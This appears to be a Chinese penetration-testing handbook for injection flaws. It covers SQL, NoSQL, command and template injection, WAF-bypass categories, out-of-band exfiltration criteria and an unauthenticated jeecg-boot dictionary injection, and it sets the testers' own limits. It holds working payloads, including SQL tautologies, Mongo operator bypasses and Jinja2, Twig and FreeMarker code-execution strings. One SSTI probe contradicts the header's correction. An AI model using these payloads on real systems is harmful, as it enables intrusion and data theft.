> 进站勾完标准见 `dig-scope` §4.2.1：能看出条数/内容变化的口，每个过滤参都测；只回「请登录」整段 N/A。按栈选探针（JSON/Mongo 操作符、搜索框 ES、Java HQL/SpEL、有模板 SSTI；SQL 面仍走引号/布尔/延时）。405 后换位置不只有换编码。
> SSTI 部分已独立成篇并以 `ssti-test.md` 为准（双探针判别；本篇旧 SSTI 段的 Thymeleaf `#{7*7}` 探针已纠为 `[[${7*7}]]`）。
> 短表「列表筛选项 OR + total」「邮件订阅 iframe 同目录 list」用标题搜。WooYun 统计 / sqlmap --os-shell / 反弹 shell / 英文附件已砍；现场按栈自己变，不靠教材。

# 注入类漏洞测试手册（SQL注入 / 命令注入 / SSTI）

## SQL 注入

### 列表筛选项 OR + total（ES / 搜索列表）

企业流水、消费、员工名单这类列表，筛的是 `employeeName` / 姓名 / 关键字，回包带 `total` / `totalNum` / `totalSize`，后端经常是 ES 或「能跑一段 SQL 的搜索」。

**这枪很险。** `or (1)=(1)` 在流水/ES 上等于「去掉租户和日期，把全库匹配一遍」。回包 total 上亿是常态，一次查询就能打满集群、拖垮列表、把别的企业流水打到你屏幕上。证明用 **total 数字差分 + 第一条能看出不是自己的** 就停。

1. 先填不存在的串，应空或几条。  
2. 再布尔假：`')and (1)=(2)--` 仍应空（证明能改逻辑，还没放开全库）。  
3. 最后才恒真：`1')or (1)=(1)--+A`（`1=1` 被拦改 `(1)=(1)`）。**只打一枪。** 只看 total，pageSize 保持 1～5。  
4. 空/个位 → 十万、百万、上亿，且第一条是**别的员工/别的企业**流水，才算成。证明到此结束。  
5. **只约束本枪（OR 恒真打 ES/流水全库）：** 同一 payload 不连打/重放，pageSize 不拉满，不点下一页/导出，本枪不用 sqlmap `--dump` / `--risk=3`，不打到删除/更新口。打挂集群不算证明。  
6. 模糊搜索把 `or` 当关键字、或涨出来全是本企业本职可读 → 假点，不报。ES 只吃 Query DSL、这段 SQL 当普通字符串 → 换 DSL/`$where`，别死磕。

这是开场，不是只准打这一条，也**不是**禁止所有注入抽数。UNION / 延时 / 报错 / WAF 编码 / 其它注入口现场按栈自己变；延时比 OR 恒真更安全时优先延时。

### 邮件订阅 iframe 同目录 list（短表有指针）

认：邮件订阅嵌在 iframe 里；同目录 list 的 `key` 当鉴权、拼进 SQL。常见皮是 订阅表单皮 / `alertform.../main/index.php?id=租户`。

打（不登录）：

1. 从 iframe 抄租户 id  
2. 打同目录 `GET /main/list.php?key=`  
3. `key` 被拼进 SQL 当鉴权。`1' OR client_id=租户 LIMIT 1#`（只要这一枪）

算成：回包是该租户订户姓名/邮箱/电话。Wrong Key / 空数组是对照。

假点：没有 list.php；key 走常量比较或预编译。单站没中不删短表这行。不要对全站同皮客户开 FOFA。

### 快速检测

单引号 / 布尔假真 / 延时。405 后换 query / json / header / path。本枪 OR+total **不用** sqlmap `--dump` / `--os-shell`。

### JSON / Mongo 操作符（按栈，不是每个 path 喷引号）

`{"$ne":""}` / `{"$gt":""}` / `password[$ne]=x`。登录框不当业务参。出他主体或稳定差分才算。

## 命令注入

常见口：filename / ip / ping / 转换 / 诊断页。探针 `;id` / `|id` / `$(id)` / 延时 `sleep 5`。证伪即可，不要本机反弹 shell 当教材。

## SSTI（服务端模板注入）

### 检测 Payload

```
{{7*7}}          → 如果返回 49，存在 SSTI
${7*7}           → Java/FreeMarker
<%= 7*7 %>       → ERB (Ruby)
#{7*7}           → Ruby
*{7*7}           → Thymeleaf (Spring)
```

### 常见框架利用

```python
# Jinja2 (Python/Flask)
{{config}}                           # 信息泄露
{{''.__class__.__mro__[2].__subclasses__()}}  # 获取类
# RCE:
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}

# Twig (PHP)
{{_self.env.registerUndefinedFilterCallback("exec")}}
{{_self.env.getFilter("id")}}

# FreeMarker (Java)
<#assign ex="freemarker.template.utility.Execute"?new>
${ex("id")}
```

---

## 升链补强（方言差异 / 带外信道 / WAF 绕过形态 / 升链步骤树）

> 本章补「差分确认之后怎么把数据打出来、打不动时怎么绕」。进站勾完标准与开场枪在上面各节；红线照 `lanes/sql-injection/README.md`（不 drop、不整表拖、敏感表首行脱敏即停、OOB 只打自控接收端）。

### 数据库方言差异（报错与盲注特征）

| 方言 | 报错特征（认栈） | 盲注特征 | 备注 |
|------|------------------|----------|------|
| MySQL | `You have an error in your SQL syntax` 类语法报错带引号位置；报错注入函数回显带 XML/路径串 | 延时函数稳定、布尔差分快 | 最常见；注释符 `-- `（带空格）与 `#` |
| MSSQL | `SqlException` / ODBC 驱动文案；类型转换报错常直接回显 | waitfor 类延时；堆叠分号历史可执行 | 报错信息常吐表名/列名，优先吃报错 |
| Oracle | `ORA-xxxxx` 编号报错；类型不匹配报错回显 | 管道/锁类延时包；UNION 要补全 FROM dual 形态 | 报错严、盲注多；字符串拼接用 `||` |
| PostgreSQL | `ERROR:` 前缀带 `pg_` 类对象名；cast 类型报错回显 | pg_sleep 类延时稳定 | 注释符 `--`；cast 语法族 |
| SQLite | `near "...": syntax error` 带 token 名 | 无 sleep，用大 blob 生成做负载/时延差分 | 文件库，注释符 `--` |

用法：先用报错文案认栈（一枪带出栈名就别猜方言）；认不出栈再按延时函数逐个试。**能用延时不用 OR 恒真**（恒真险枪只在列表 total 面收窄使用，见上半「列表筛选项」）。

### 带外信道（DNS/HTTP 外带的判别条件）

三样**同时**成立才上带外：① 无回显（写入不回读、报错被吞）；② 无延时差分（延时函数被拦/被禁）；③ 出数需求刚性。否则优先回显 > 报错 > 延时三通道。

- **DNS 外带判别条件**：注入点能把「受控域名拼接数据」送进解析链（按栈自变：字符串函数构造、查询外带函数族）。接收端**只打自控接收端**（自建 `oob.example.com` 型 DNS/HTTP 接收器），禁第三方公共 dnslog 平台外带目标数据（红线同源）。
- **HTTP 外带判别条件**：目标栈有出网 HTTP 能力（UTL_HTTP/BULK INSERT/xp_cmdshell 一族按栈判）；同样只打自控接收端。
- **半条口径**：只收到 DNS 查询、没有数据段 = 只证注入存在（差分已够），不算带外出数；回包带出数据段才算。

### WAF 下的绕过形态分类（配合 `waf-bypass.md`）

WAF 拦了差分参数再开绕过，**绕过是手段不是目标**（对齐 lanes 入口流程）。先判形态（403/挑战页/自定义拦截页回包），再按类换，一类换三种都拦就换类，不跟单类死磕：

| 形态 | 手法族 | 详表 |
|------|--------|------|
| 编码类 | URL 双重编码、大小写/内联注释分割关键词、Unicode 变体 | `waf-bypass.md` §2.1、§2.10 |
| 分块类 | chunked 传输拆词、HTTP/2 二进制帧拆词、multipart 边界滥用 | `waf-bypass.md` §2.2、§2.3、§2.8 |
| 参数污染 HPP | 同名参数多值（WAF 查一个、后端取另一个），method/位置双测 | `waf-bypass.md` §2.4 |
| 位置迁移 | query → JSON body / header / cookie / path 换位；405 后换位置不只有换编码 | 上半进站口径 + `waf-bypass.md` §2.7 |

### 从差分到数据的升链步骤树

```
差分确认（布尔/延时/报错任一出稳定差分）
├─ 1. 注入点归属：哪个参数、进的哪条语句（SELECT/INSERT/ORDER/LIKE 决定通道上限）
├─ 2. 认栈：报错文案/延时函数认方言（上表）
├─ 3. 通道选择：回显位（列数对齐）> 报错回显 > 延时盲注 > 带外（判别条件见上）
├─ 4. 出数最小步：库名/版本 → 表清单 → 目标表字段名 → 单表首行脱敏样例
├─ 5. 升链边界（lanes 红线）：读凭据（截断脱敏）→ 文件读写（自证文件）→ 命令执行（无害 marker）
└─ 6. 每步可回滚、每步留证；敏感表首行脱敏即停，不翻页、不导出、不 dump
```

要点：差分确认后别跳步——没认栈就上盲注长轮询是浪费且拖速率闸；出数停在「证明所需最小行」；报告口径按 `rules/vuln-report-format.md`（注入出他主体的数才起高危）。

## 框架字典口路径段注入（jeecg-boot 族 · 2026-10-01 自短表簇五并入）

- **认**：前端 chunk 出现 `sys/dict/getDictItems/` 调用，路径三段「表名,取值列,标识列」形态。
- **打**：不登录把三段换成 information_schema / 任意表列条件（取值列可吃 database/version）；对照其它路径回「Token 失效」，证明鉴权组件没盖住这口。
- **成**：库名 / 版本 / 全库表清单 / 任意表行数据（按 vuln-report-format 定级）。
- **假点**：字典口只吃预置键、参数化查询、非 jeecg 系皮。
